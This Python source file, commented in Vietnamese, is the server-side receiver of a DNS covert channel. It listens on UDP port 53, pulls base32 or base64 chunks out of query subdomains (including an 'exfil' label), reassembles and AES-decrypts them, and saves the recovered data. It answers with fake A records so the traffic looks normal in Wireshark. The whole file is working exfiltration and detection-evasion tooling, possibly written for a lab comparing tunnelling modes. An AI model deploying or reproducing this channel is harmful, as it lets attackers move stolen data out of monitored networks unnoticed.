#!/usr/bin/env python3
"""
DNS Covert Channel — Receiver (VPS DNS Server)
================================================
Chạy trên VPS Ubuntu, lắng nghe UDP port 53.
Nhận DNS query, trích xuất data ẩn, giải mã AES-256-GCM.

Tự xây DNS server từ đầu bằng raw UDP socket — không dùng thư viện DNS.
Trả lời DNS response hợp lệ để Wireshark thấy "DNS query bình thường".

Ví dụ:
  sudo python3 dns_receiver.py --mode auto --key "MySecret"
  sudo python3 dns_receiver.py --mode subdomain --key "MySecret" --port 53

Yêu cầu: quyền root (bind port 53), pycryptodome
"""

import argparse
import base64
import binascii
import configparser
import os
import socket
import struct
import sys
import time
from collections import defaultdict
from datetime import datetime
from hashlib import sha256
from pathlib import Path

try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("[!] pip install pycryptodome")


# ═══════════════════════════════════════════════════════
#  Crypto
# ═══════════════════════════════════════════════════════

def derive_key(passphrase: str) -> bytes:
    return sha256(passphrase.encode("utf-8")).digest()

def decrypt(blob: bytes, passphrase: str) -> bytes | None:
    if len(blob) < 28:
        return None
    key = derive_key(passphrase)
    nonce, ct, tag = blob[:12], blob[12:-16], blob[-16:]
    try:
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(ct, tag)
    except (ValueError, KeyError):
        return None


# ═══════════════════════════════════════════════════════
#  DNS Parser (thủ công theo RFC 1035)
# ═══════════════════════════════════════════════════════

def parse_dns_query(data: bytes) -> dict | None:
    """Parse DNS query packet, trả về domain name và metadata."""
    if len(data) < 12:
        return None

    tx_id = struct.unpack("!H", data[0:2])[0]
    flags = struct.unpack("!H", data[2:4])[0]
    qdcount = struct.unpack("!H", data[4:6])[0]

    if qdcount < 1:
        return None

    # Parse QNAME
    offset = 12
    labels = []
    while offset < len(data):
        length = data[offset]
        if length == 0:
            offset += 1
            break
        if length > 63:  # Compression pointer — không xử lý
            offset += 2
            break
        offset += 1
        label = data[offset:offset + length].decode("ascii", errors="replace")
        labels.append(label)
        offset += length

    if offset + 4 > len(data):
        return None

    qtype = struct.unpack("!H", data[offset:offset + 2])[0]
    qclass = struct.unpack("!H", data[offset + 2:offset + 4])[0]

    domain = ".".join(labels)

    return {
        "tx_id": tx_id,
        "domain": domain,
        "labels": labels,
        "qtype": qtype,
        "qclass": qclass,
        "raw": data,
    }


def build_dns_response(query_data: bytes, tx_id: int, ip: str = "127.0.0.1") -> bytes:
    """
    Xây DNS response hợp lệ cho A query.
    Trả về IP giả — để Wireshark thấy "Standard query response A 127.0.0.1".
    """
    # Copy query header, set response flags
    flags = 0x8180  # Response, No error, Recursion Available
    # Rewrite header
    header = struct.pack("!HHHHHH",
                         tx_id,
                         flags,
                         1,  # Questions
                         1,  # Answers
                         0,  # Authority
                         0)  # Additional

    # Question section — copy từ query (skip header 12 bytes)
    # Tìm hết question section
    offset = 12
    while offset < len(query_data) and query_data[offset] != 0:
        offset += 1 + query_data[offset]
    offset += 1 + 4  # null byte + QTYPE + QCLASS
    question = query_data[12:offset]

    # Answer section: pointer to name + A record
    answer = struct.pack("!H", 0xC00C)  # Pointer to name in question
    answer += struct.pack("!HHI", 1, 1, 60)  # Type A, Class IN, TTL 60
    answer += struct.pack("!H", 4)  # RDLENGTH
    answer += socket.inet_aton(ip)  # IP address

    return header + question + answer


# ═══════════════════════════════════════════════════════
#  Base32 helpers
# ═══════════════════════════════════════════════════════

def b32_decode(s: str) -> bytes:
    s = s.upper()
    pad = (8 - len(s) % 8) % 8
    s += "=" * pad
    return base64.b32decode(s)


# ═══════════════════════════════════════════════════════
#  Session Tracker
# ═══════════════════════════════════════════════════════

TUNNEL_DOMAIN = "tun.local"
BLATANT_DOMAIN = "tun.vpnoverdns.com"
SESSION_TIMEOUT = 30.0


class SessionTracker:
    def __init__(self, psk: str, output_dir: Path):
        self.psk = psk
        self.output_dir = output_dir
        self.output_dir.mkdir(parents=True, exist_ok=True)

        self.subdomain_sessions: dict[str, dict] = {}

        self.stats = {
            "total_queries": 0,
            "blatant_decoded": 0,
            "subdomain_decoded": 0,
            "decrypt_failures": 0,
        }

    def handle_query(self, parsed: dict, src_addr: tuple, mode: str):
        self.stats["total_queries"] += 1
        domain = parsed["domain"]
        labels = parsed["labels"]
        qtype = parsed["qtype"]
        now = time.time()
        src_ip = src_addr[0]

        # ─── Blatant detection ───
        if mode in ("blatant", "auto"):
            if qtype == 16 and (TUNNEL_DOMAIN in domain or BLATANT_DOMAIN in domain):  # TXT query
                self._handle_blatant(src_ip, parsed)
                return
            # Also detect very long subdomains with base64-like content
            if any(len(l) > 40 for l in labels) and "exfil" in domain:
                self._handle_blatant(src_ip, parsed)
                return

        # ─── Subdomain detection ───
        if mode in ("subdomain", "auto"):
            if domain.endswith(TUNNEL_DOMAIN) and qtype == 1:
                self._handle_subdomain(src_ip, labels, now)
                return

    # ─── Blatant ───

    def _handle_blatant(self, src: str, parsed: dict):
        labels = parsed["labels"]
        # Tìm data labels (trước "exfil" hoặc session_id)
        try:
            # Format: <b64_chunks>.exfil.<session>.<tunnel_domain>
            exfil_idx = None
            for i, l in enumerate(labels):
                if l == "exfil":
                    exfil_idx = i
                    break

            if exfil_idx is None:
                # Try: all labels before session.tun.local
                data_labels = labels[:-3]  # Remove last 3 (seq, session, tun, local)
            else:
                data_labels = labels[:exfil_idx]

            b64data = "".join(data_labels)
            encrypted = base64.b64decode(b64data + "==")  # Add padding
        except Exception:
            return

        plaintext = decrypt(encrypted, self.psk)
        if plaintext is None:
            self.stats["decrypt_failures"] += 1
            print(f"  [BLATANT] ✗ Từ {src} — giải mã thất bại")
            return

        self.stats["blatant_decoded"] += 1
        self._output(src, "blatant", plaintext)

    # ─── Subdomain ───

    def _handle_subdomain(self, src: str, labels: list[str], now: float):
        """
        Format: <data>.<seq_hex>.<session>.<tun>.<local>
        START:  <total_hex>.00.<session>.tun.local
        DATA:   <b32_chunk>.<seq_hex>.<session>.tun.local
        END:    <crc32_hex>.<seq_hex>.<session>.tun.local
        """
        if len(labels) < 4:
            return

        # Parse: labels[-1]="local", labels[-2]="tun", labels[-3]=session
        session_id = labels[-3]
        try:
            seq = int(labels[-4], 16)
        except (ValueError, IndexError):
            return
        data_part = labels[0] if len(labels) >= 5 else ""

        key = session_id

        if seq == 0:
            # START — data_part = total chunks (hex)
            try:
                total = int(data_part, 16)
            except ValueError:
                return
            self.subdomain_sessions[key] = {
                "total": total,
                "chunks": {},
                "start_time": now,
                "last_time": now,
                "src": src,
            }
            print(f"  [SUBDOMAIN] Session mới từ {src} (id={session_id}, "
                  f"expect {total} chunks)")
            return

        if key not in self.subdomain_sessions:
            return

        sess = self.subdomain_sessions[key]
        sess["last_time"] = now
        total = sess["total"]

        if seq == total + 1:
            # END — data_part = CRC32 hex
            try:
                received_crc = int(data_part, 16)
            except ValueError:
                return
            self._reassemble_subdomain(key, received_crc)
            return

        if 1 <= seq <= total:
            sess["chunks"][seq] = data_part

    def _reassemble_subdomain(self, key: str, received_crc: int):
        sess = self.subdomain_sessions.pop(key, None)
        if not sess:
            return

        total = sess["total"]
        chunks = sess["chunks"]
        src = sess["src"]

        missing = [i for i in range(1, total + 1) if i not in chunks]
        if missing:
            print(f"  [SUBDOMAIN] ✗ Từ {src} — thiếu {len(missing)} gói: "
                  f"{missing[:10]}...")
            return

        # Ghép base32 data
        encoded = "".join(chunks[i] for i in range(1, total + 1))

        try:
            encrypted = b32_decode(encoded)
        except Exception as e:
            print(f"  [SUBDOMAIN] ✗ Base32 decode lỗi: {e}")
            return

        # Verify CRC32
        expected_crc = binascii.crc32(encrypted) & 0xFFFFFFFF
        if expected_crc != received_crc:
            print(f"  [SUBDOMAIN] ✗ CRC32 mismatch: expected 0x{expected_crc:08X}, "
                  f"got 0x{received_crc:08X}")
            return

        # Decrypt
        plaintext = decrypt(encrypted, self.psk)
        if plaintext is None:
            self.stats["decrypt_failures"] += 1
            print(f"  [SUBDOMAIN] ✗ Từ {src} — giải mã thất bại")
            return

        elapsed = sess["last_time"] - sess["start_time"]
        throughput = (len(plaintext) * 8) / elapsed if elapsed > 0 else 0
        self.stats["subdomain_decoded"] += 1
        print(f"  [SUBDOMAIN] ✓ {total} queries trong {elapsed:.2f}s "
              f"({throughput:.1f} bps)")
        self._output(src, "subdomain", plaintext)

    # ─── Output ───

    def _output(self, src: str, channel: str, plaintext: bytes):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            text = plaintext.decode("utf-8")
        except UnicodeDecodeError:
            text = None

        print(f"\n{'='*60}")
        print(f"  ★ DỮ LIỆU NHẬN ĐƯỢC")
        print(f"  Thời gian : {timestamp}")
        print(f"  Nguồn     : {src}")
        print(f"  Kênh      : {channel}")
        print(f"  Kích thước: {len(plaintext)} bytes")
        if text:
            print(f"  Nội dung  : {text}")
        print(f"{'='*60}\n")

        outfile = self.output_dir / f"{channel}_{datetime.now().strftime('%H%M%S')}_{src}.txt"
        with open(outfile, "wb") as f:
            f.write(plaintext)
        print(f"  → Đã lưu: {outfile}")

    def cleanup_stale(self):
        now = time.time()
        stale = [k for k, v in self.subdomain_sessions.items()
                 if now - v.get("last_time", now) > SESSION_TIMEOUT]
        for k in stale:
            print(f"  [CLEANUP] Session timeout: {k}")
            del self.subdomain_sessions[k]

    def print_stats(self):
        print(f"\n{'─'*40}")
        print("  THỐNG KÊ PHIÊN LÀM VIỆC")
        print(f"{'─'*40}")
        for k, v in self.stats.items():
            print(f"  {k:25s}: {v}")
        print(f"{'─'*40}")


# ═══════════════════════════════════════════════════════
#  DNS Server Loop
# ═══════════════════════════════════════════════════════

def run_dns_server(bind_ip: str, port: int, tracker: SessionTracker,
                   mode: str, pcap_log: Path | None):
    """Main loop: nhận DNS query, xử lý, trả response."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((bind_ip, port))
    sock.settimeout(5)  # Cho cleanup loop

    # Optional: log raw queries cho phân tích
    log_file = None
    if pcap_log:
        pcap_log.parent.mkdir(parents=True, exist_ok=True)
        log_file = open(pcap_log, "a")

    print(f"[*] DNS server listening on {bind_ip}:{port}")
    print(f"[*] Mode: {mode}")
    print(f"[*] Đang lắng nghe DNS queries... (Ctrl+C để dừng)\n")

    try:
        while True:
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                tracker.cleanup_stale()
                continue

            parsed = parse_dns_query(data)
            if parsed is None:
                continue

            # Log query
            if log_file:
                ts = datetime.now().isoformat()
                log_file.write(f"{ts}\t{addr[0]}\t{parsed['qtype']}\t"
                               f"{parsed['domain']}\n")
                log_file.flush()

            # Xử lý
            tracker.handle_query(parsed, addr, mode)

            # Trả DNS response hợp lệ (để Wireshark thấy bình thường)
            try:
                response = build_dns_response(data, parsed["tx_id"])
                sock.sendto(response, addr)
            except Exception:
                pass

    except KeyboardInterrupt:
        pass
    finally:
        sock.close()
        if log_file:
            log_file.close()


# ═══════════════════════════════════════════════════════
#  Main
# ═══════════════════════════════════════════════════════

def load_config():
    cfg = {}
    for p in [Path(__file__).resolve().parent.parent / "config.ini",
              Path("config.ini")]:
        if p.exists():
            cp = configparser.ConfigParser()
            cp.read(str(p))
            if "general" in cp:
                cfg["psk"] = cp["general"].get("psk", "")
            if "receiver" in cp:
                cfg["output_dir"] = cp["receiver"].get("output_dir", "./received")
            break
    return cfg


def main():
    cfg = load_config()

    parser = argparse.ArgumentParser(description="DNS Covert Channel Receiver")
    parser.add_argument("--mode", "-m",
                        choices=["blatant", "subdomain", "auto"],
                        default="auto")
    parser.add_argument("--key", "-k", default=cfg.get("psk", ""),
                        help="Pre-shared key")
    parser.add_argument("--port", "-p", type=int, default=53)
    parser.add_argument("--bind", "-b", default="0.0.0.0")
    parser.add_argument("--output", "-o", default=cfg.get("output_dir", "./received"))
    parser.add_argument("--log", "-l", default="./logs/dns_queries.log",
                        help="Log file cho DNS queries")
    args = parser.parse_args()

    if not args.key:
        sys.exit("[!] Chưa có PSK. Dùng --key hoặc sửa config.ini")

    if args.port < 1024 and os.geteuid() != 0:
        sys.exit("[!] Cần root để bind port < 1024. Chạy: sudo python3 ...")

    tracker = SessionTracker(args.key, Path(args.output))

    mode_names = {
        "auto":      "🔄 AUTO-DETECT",
        "blatant":   "🔴 BLATANT",
        "subdomain": "🟢 SUBDOMAIN",
    }

    print("=" * 65)
    print(f"  DNS Covert Channel Receiver — {mode_names[args.mode]}")
    print(f"  Bind: {args.bind}:{args.port} | Decryption: AES-256-GCM")
    print(f"  Output: {args.output}")
    print("=" * 65)

    run_dns_server(args.bind, args.port, tracker, args.mode,
                   Path(args.log) if args.log else None)

    tracker.print_stats()
    print("[*] Receiver đã dừng.")


if __name__ == "__main__":
    main()
